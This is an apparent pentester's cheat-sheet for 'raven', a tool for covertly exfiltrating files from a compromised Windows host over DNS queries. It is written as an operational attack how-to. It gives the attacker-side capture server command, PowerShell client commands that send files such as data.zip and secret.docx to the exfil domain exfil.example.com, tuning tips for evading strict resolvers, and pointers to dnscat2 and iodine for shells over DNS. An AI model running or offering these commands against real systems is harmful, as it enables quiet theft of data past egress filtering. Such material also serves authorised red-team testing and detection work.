# Introduction

+ raven is an exfiltration tool by CyberVaca, designed to push files or data out of a compromised host using covert channels.
+ The classic raven flow is DNS-based exfiltration: encode files and send them as DNS queries to your authoritative nameserver, which reassembles the data.
+ It fits tunnel/egress-filtered scenarios where HTTP(S)/SMB upload is blocked but DNS or other UDP queries still pass.
+ It's a small, scriptable utility (PowerShell/GO builds available depending on the edition) — keep it in your "quiet exfil" toolbox.

# Commands

1. **Server-side capture (attacker box, listening for DNS-encoded data):**
```bash
$ python3 ravenserver.py --domain exfil.example.com --port 53
```
+ Acts as an authoritative-style server; incoming chunks under `<chunk>.exfil.example.com` are decoded and reassembled.

2. **Client-side exfil over DNS (Windows/PowerShell target):**
```powershell
PS C:\> Import-Module raven.ps1; raven -Domain exfil.example.com -File C:\Users\Public\data.zip
```
+ Encodes and pushes the file out DNS-query at a time; the server writes the assembled file.

3. **Chunk sizing/tuning (larger chunks = faster but more resilient resolvers needed):**
```powershell
PS C:\> raven -Domain exfil.example.com -File secret.docx -ChunkSize 200
```
+ Larger chunks get dropped by strict resolvers; lower it (100-120) if reassembly fails.

4. **Verify capture on the server output directory:**
```bash
$ ls -la ./exfil_output/
```

## Options

+ `-Domain host` — the exfil domain; your authoritative NS must point to the capture server.
+ `-File path` — the local file to encode and exfiltrate.
+ `-ChunkSize N` — bytes per DNS label/query.
+ `--port 53` / `--output dir` — server capture port and reassembly output folder.

## Notes

+ The project is small and not consistently maintained — check CyberVaca's GitHub for the current fork/build.
+ Kali: no standard apt package — clone the repo (`git clone https://github.com/...raven.git`) and run from source; Arch: same, or `yay -S raven-exfil` style AUR if one exists.
+ Requires authoritative DNS control (own a domain, set NS records to your box) OR the ability to receive the raw queries directly on your IP.
+ Downfall vs dnscat2: raven is a one-shot exfil, dnscat2 gives an ongoing channel; pick by use case.
+ For interactive shells over DNS, use `dnscat2`/`iodine`; raven shines when you just want files OUT, quietly.
